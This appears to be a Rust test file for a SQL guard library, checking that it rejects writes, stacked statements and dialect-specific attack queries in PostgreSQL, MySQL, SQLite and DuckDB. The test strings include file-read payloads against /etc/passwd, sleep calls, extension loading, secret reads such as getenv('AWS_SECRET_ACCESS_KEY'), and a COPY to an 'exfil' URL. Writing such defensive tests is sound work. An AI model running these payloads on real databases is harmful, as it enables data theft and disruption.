use data2dash_sqlguard::{Dialect, ErrorCode, check};

const ALL_DIALECTS: [Dialect; 4] = [
    Dialect::PostgreSql,
    Dialect::MySql,
    Dialect::Sqlite,
    Dialect::DuckDb,
];

fn assert_rejected_all_dialects(cases: &[&str]) {
    for &dialect in &ALL_DIALECTS {
        for sql in cases {
            let res = check(sql, dialect);
            assert!(
                res.is_err(),
                "expected {dialect:?} to reject SQL:\n{sql}\nbut got: {res:?}"
            );
            let err = res.unwrap_err();
            assert!(err.line >= 1, "expected 1-based line for {sql}: {err:?}");
            assert!(
                err.column >= 1,
                "expected 1-based column for {sql}: {err:?}"
            );
            assert!(!err.message_key.is_empty());
        }
    }
}

fn assert_rejected_in(dialect: Dialect, cases: &[&str]) {
    for sql in cases {
        let res = check(sql, dialect);
        assert!(
            res.is_err(),
            "expected {dialect:?} to reject SQL:\n{sql}\nbut got: {res:?}"
        );
        let err = res.unwrap_err();
        assert!(err.line >= 1);
        assert!(err.column >= 1);
        assert!(!err.message_key.is_empty());
    }
}

#[test]
fn rejects_empty_and_whitespace_only() {
    assert_rejected_all_dialects(&[
        "",
        "   \n\t  ",
        ";",
        ";;",
        "-- just a comment",
        "/* comment */",
    ]);
}

#[test]
fn rejects_dml_ddl_and_utility_statements_everywhere() {
    assert_rejected_all_dialects(&[
        "INSERT INTO orders (id) VALUES (1)",
        "UPDATE orders SET total_cents = 0 WHERE id = 1",
        "DELETE FROM orders WHERE id = 1",
        "DROP TABLE orders",
        "ALTER TABLE orders ADD COLUMN x INT",
        "CREATE TABLE evil (id INT)",
        "CREATE VIEW v AS SELECT 1",
        "TRUNCATE TABLE orders",
        "GRANT ALL ON orders TO public",
        "REVOKE SELECT ON orders FROM public",
        "COPY orders TO '/tmp/out.csv'",
        "COPY orders FROM '/tmp/in.csv'",
        "EXPLAIN SELECT * FROM orders",
        "EXPLAIN ANALYZE SELECT * FROM orders",
        "PREPARE p AS SELECT 1",
        "EXECUTE p",
        "CALL some_proc()",
        "SET search_path TO public",
        "BEGIN",
        "COMMIT",
        "ROLLBACK",
        "VACUUM",
        "ANALYZE orders",
        "TABLE orders",
        "VALUES (1, 2)",
    ]);
}

#[test]
fn rejects_stacked_statements_everywhere() {
    assert_rejected_all_dialects(&[
        "SELECT 1; SELECT 2",
        "SELECT * FROM orders; DROP TABLE orders",
        "SELECT * FROM orders; -- trailing\nDELETE FROM orders",
        "SELECT 1 /* ok */; UPDATE orders SET status = 'x'",
        "SELECT 1; PRAGMA table_info('orders')",
    ]);
}

#[test]
fn rejects_nested_cte_writes_and_subquery_writes() {
    assert_rejected_all_dialects(&[
        "WITH w AS (INSERT INTO orders VALUES (1) RETURNING *) SELECT * FROM w",
        "WITH w AS (UPDATE orders SET total_cents = 0 RETURNING *) SELECT * FROM w",
        "WITH w AS (DELETE FROM orders RETURNING *) SELECT * FROM w",
        "WITH a AS (SELECT * FROM orders), b AS (DELETE FROM orders RETURNING *) SELECT * FROM a",
        "SELECT * FROM (DELETE FROM orders RETURNING *) t",
        "WITH w AS (MERGE INTO orders USING customers ON orders.customer_id = customers.id WHEN MATCHED THEN DELETE) SELECT * FROM w",
    ]);
}

#[test]
fn rejects_select_into_and_into_outfile_and_dumpfile() {
    assert_rejected_all_dialects(&[
        "SELECT * INTO new_orders FROM orders",
        "SELECT * INTO TEMPORARY TABLE tmp_orders FROM orders",
        "SELECT id, name INTO OUTFILE '/tmp/customers.csv' FROM customers",
        "SELECT id, name FROM customers INTO OUTFILE '/tmp/customers.csv'",
        "SELECT id, name INTO DUMPFILE '/tmp/customers.bin' FROM customers",
        "SELECT id, name FROM customers INTO DUMPFILE '/tmp/customers.bin'",
        "SELECT id INTO @my_var FROM customers LIMIT 1",
        "SELECT * FROM (SELECT id INTO tmp_tbl FROM orders) x",
    ]);
}

#[test]
fn rejects_row_locking_clauses() {
    assert_rejected_all_dialects(&[
        "SELECT * FROM orders FOR UPDATE",
        "SELECT * FROM orders FOR UPDATE OF orders NOWAIT",
        "SELECT * FROM orders FOR UPDATE SKIP LOCKED",
        "SELECT * FROM orders FOR SHARE",
        "SELECT * FROM (SELECT * FROM orders FOR UPDATE) sub",
        "WITH cte AS (SELECT * FROM orders FOR UPDATE) SELECT * FROM cte",
    ]);
}

#[test]
fn rejects_comments_tricks_and_optimizer_hints() {
    assert_rejected_all_dialects(&[
        "SELECT /*+ MAX_EXECUTION_TIME(0) */ * FROM orders",
        "SELECT /*+ SET_VAR(foreign_key_checks=OFF) */ 1",
        "SELECT 1 /* unclosed block comment",
        "SEL/*comment*/ECT 1",
    ]);
}

#[test]
fn rejects_mysql_version_comments_and_variables() {
    assert_rejected_in(
        Dialect::MySql,
        &[
            "SELECT /*!50000 1 */",
            "SELECT 1 /*!50000 , SLEEP(5) */",
            "/*!50000 DROP TABLE orders */",
            "SELECT 1 /*!80000 INTO OUTFILE '/tmp/pwn' */",
            "SELECT /*! 1 + 1 */",
            "SELECT /*+ NO_ICP(orders) */ * FROM orders",
            "SELECT @rownum := @rownum + 1 FROM orders",
            "SELECT (@x := id) FROM orders",
            "SELECT @secret FROM orders",
            "SELECT @@version",
            "SELECT @@global.datadir",
            "LOCK TABLES orders READ",
            "LOCK TABLES orders WRITE",
            "UNLOCK TABLES",
            "SELECT BENCHMARK(10000000, SHA1('abc'))",
            "SELECT GET_LOCK('my_lock', 10)",
            "SELECT RELEASE_LOCK('my_lock')",
            "SELECT LOAD_FILE('/etc/passwd')",
            "SELECT load_file('/etc/passwd')",
            "SELECT `LOAD_FILE`('/etc/passwd')",
            "SELECT mysql.SLEEP(5)",
            "SELECT sys.execute_prepared_stmt('DROP TABLE orders')",
            "SELECT SLEEP(5)",
            "SELECT sleep(5)",
            "SELECT * FROM orders WHERE SLEEP(1) = 0",
        ],
    );
}

#[test]
fn rejects_postgresql_attacks_including_schema_quoted_mixed_case() {
    assert_rejected_in(
        Dialect::PostgreSql,
        &[
            "SELECT pg_read_file('/etc/passwd')",
            "SELECT PG_READ_FILE('/etc/passwd')",
            "SELECT pg_catalog.pg_read_file('/etc/passwd')",
            "SELECT \"pg_catalog\".\"pg_read_file\"('/etc/passwd')",
            "SELECT \"pg_read_Binary_file\"('/etc/passwd')",
            "SELECT pg_stat_file('/etc/passwd')",
            "SELECT * FROM pg_ls_dir('/etc')",
            "SELECT * FROM pg_ls_logdir()",
            "SELECT * FROM pg_ls_waldir()",
            "SELECT lo_import('/etc/passwd')",
            "SELECT lo_export(12345, '/tmp/out')",
            "SELECT lo_create(0)",
            "SELECT lo_open(123, 131072)",
            "SELECT lo_write(0, '\\x41')",
            "SELECT lo_unlink(12345)",
            "SELECT lo_get(12345)",
            "SELECT * FROM dblink('host=192.0.2.1 dbname=x', 'SELECT 1') AS t(a int)",
            "SELECT dblink_exec('host=192.0.2.1', 'DELETE FROM orders')",
            "SELECT public.dblink_connect('c', 'host=192.0.2.1')",
            "SELECT query_to_xml('DELETE FROM orders RETURNING *', false, true, '')",
            "SELECT \"Query_To_Xml\"('SELECT 1', false, true, '')",
            "SELECT table_to_xml('orders', false, true, '')",
            "SELECT currval('orders_id_seq')",
            "SELECT nextval('orders_id_seq')",
            "SELECT setval('orders_id_seq', 1)",
            "SELECT lastval()",
            "SELECT set_config('statement_timeout', '0', false)",
            "SELECT pg_catalog.\"set_config\"('role', 'postgres', false)",
            "SELECT pg_sleep(10)",
            "SELECT pg_sleep_for('10 seconds')",
            "SELECT pg_sleep_until(now() + interval '10 seconds')",
            "SELECT pg_advisory_lock(1)",
            "SELECT pg_advisory_xact_lock(1)",
            "SELECT pg_try_advisory_lock(1)",
            "SELECT pg_notify('chan', 'payload')",
            "NOTIFY chan, 'payload'",
            "LISTEN chan",
            "SELECT pg_terminate_backend(1234)",
            "SELECT pg_cancel_backend(1234)",
            "SELECT pg_reload_conf()",
            "SELECT * FROM unknown_table_func('SELECT 1')",
            "SELECT * FROM XMLTABLE('//x' PASSING '<x/>' COLUMNS a text PATH '.')",
        ],
    );
}

#[test]
fn rejects_sqlite_attacks() {
    assert_rejected_in(
        Dialect::Sqlite,
        &[
            "SELECT load_extension('/tmp/evil.so')",
            "SELECT \"Load_Extension\"('/tmp/evil.so')",
            "SELECT main.load_extension('/tmp/evil.so')",
            "SELECT writefile('/tmp/pwn', 'abc')",
            "SELECT readfile('/etc/passwd')",
            "SELECT fts3_tokenizer('simple', x'00')",
            "ATTACH DATABASE '/tmp/other.db' AS other",
            "DETACH DATABASE other",
            "PRAGMA table_info(orders)",
            "PRAGMA writable_schema = ON",
            "SELECT * FROM pragma_table_info('orders')",
            "REPLACE INTO orders (id) VALUES (1)",
            "SELECT 1 /* unterminated comment",
        ],
    );
}

#[test]
fn rejects_duckdb_attacks() {
    assert_rejected_in(
        Dialect::DuckDb,
        &[
            "SELECT * FROM read_csv('/etc/passwd')",
            "SELECT * FROM read_csv_auto('https://example.com/data.csv')",
            "SELECT * FROM read_parquet('s3://bucket/data.parquet')",
            "SELECT * FROM read_json('/tmp/secret.json')",
            "SELECT * FROM read_text('/etc/passwd')",
            "SELECT * FROM read_blob('/etc/passwd')",
            "SELECT * FROM glob('/etc/*')",
            "SELECT * FROM 'file.csv'",
            "SELECT * FROM '/etc/passwd'",
            "SELECT * FROM 'https://example.com/data.parquet'",
            "SELECT * FROM 's3://bucket/*.parquet'",
            "SELECT * FROM \"file.csv\"",
            "SELECT * FROM \"/etc/passwd\"",
            "SELECT * FROM \"https://example.com/data.parquet\"",
            "FROM '/etc/passwd'",
            "FROM 'data.parquet' SELECT *",
            "SELECT * FROM query('DELETE FROM orders')",
            "SELECT * FROM query_table('orders')",
            "SELECT query('SELECT 1')",
            "SELECT read_text('/etc/passwd')",
            "SELECT glob('/etc/*')",
            "SELECT getenv('AWS_SECRET_ACCESS_KEY')",
            "SELECT duckdb_secrets()",
            "SELECT * FROM duckdb_secrets()",
            "SELECT * FROM duckdb_settings()",
            "SELECT * FROM sqlite_scan('/tmp/a.db', 'orders')",
            "SELECT * FROM postgres_scan('dbname=x', 'public', 'orders')",
            "COPY orders TO '/tmp/out.parquet' (FORMAT PARQUET)",
            "COPY (SELECT * FROM orders) TO 'https://example.com/exfil'",
            "ATTACH '/tmp/other.duckdb' AS other",
            "DETACH other",
            "INSTALL httpfs",
            "LOAD httpfs",
            "PRAGMA enable_progress_bar",
            "SET enable_external_access = true",
            "CALL duckdb_tables()",
        ],
    );
}

#[test]
fn reports_accurate_line_and_column_on_errors() {
    let sql = "SELECT id\nFROM orders\nWHERE pg_sleep(5) IS NOT NULL";
    let err = check(sql, Dialect::PostgreSql).unwrap_err();
    assert_eq!(err.code, ErrorCode::DisallowedFunction);
    assert_eq!(err.message_key, "sqlguard.error.disallowed_function");
    assert_eq!(err.line, 3);
    assert_eq!(err.column, 7);

    let stacked = "SELECT 1;\n  DROP TABLE orders";
    let err2 = check(stacked, Dialect::PostgreSql).unwrap_err();
    assert_eq!(err2.code, ErrorCode::MultipleStatements);
    assert_eq!(err2.line, 2);
}

#[test]
fn extracts_has_limit_and_referenced_tables_correctly() {
    let c1 = check("SELECT id FROM orders LIMIT 50", Dialect::PostgreSql).unwrap();
    assert!(c1.has_limit);
    assert_eq!(c1.tables, vec!["orders"]);

    let c2 = check(
        "WITH recent AS (SELECT * FROM orders WHERE total_cents > 0 LIMIT 10) \
         SELECT r.id, c.name FROM recent r JOIN public.customers c ON r.customer_id = c.id",
        Dialect::PostgreSql,
    )
    .unwrap();
    assert!(!c2.has_limit, "inner CTE limit does not limit outer query");
    assert_eq!(c2.tables, vec!["orders", "public.customers"]);

    let c3 = check("SELECT id FROM orders LIMIT ALL", Dialect::PostgreSql).unwrap();
    assert!(!c3.has_limit);

    let c4 = check(
        "SELECT id FROM orders FETCH FIRST 10 ROWS ONLY",
        Dialect::PostgreSql,
    )
    .unwrap();
    assert!(c4.has_limit);

    let c5 = check(
        "SELECT id, total_cents FROM orders WHERE ordered_at >= :start_date AND status = :status LIMIT 100",
        Dialect::PostgreSql,
    )
    .unwrap();
    assert!(c5.has_limit);
    assert_eq!(c5.tables, vec!["orders"]);
}
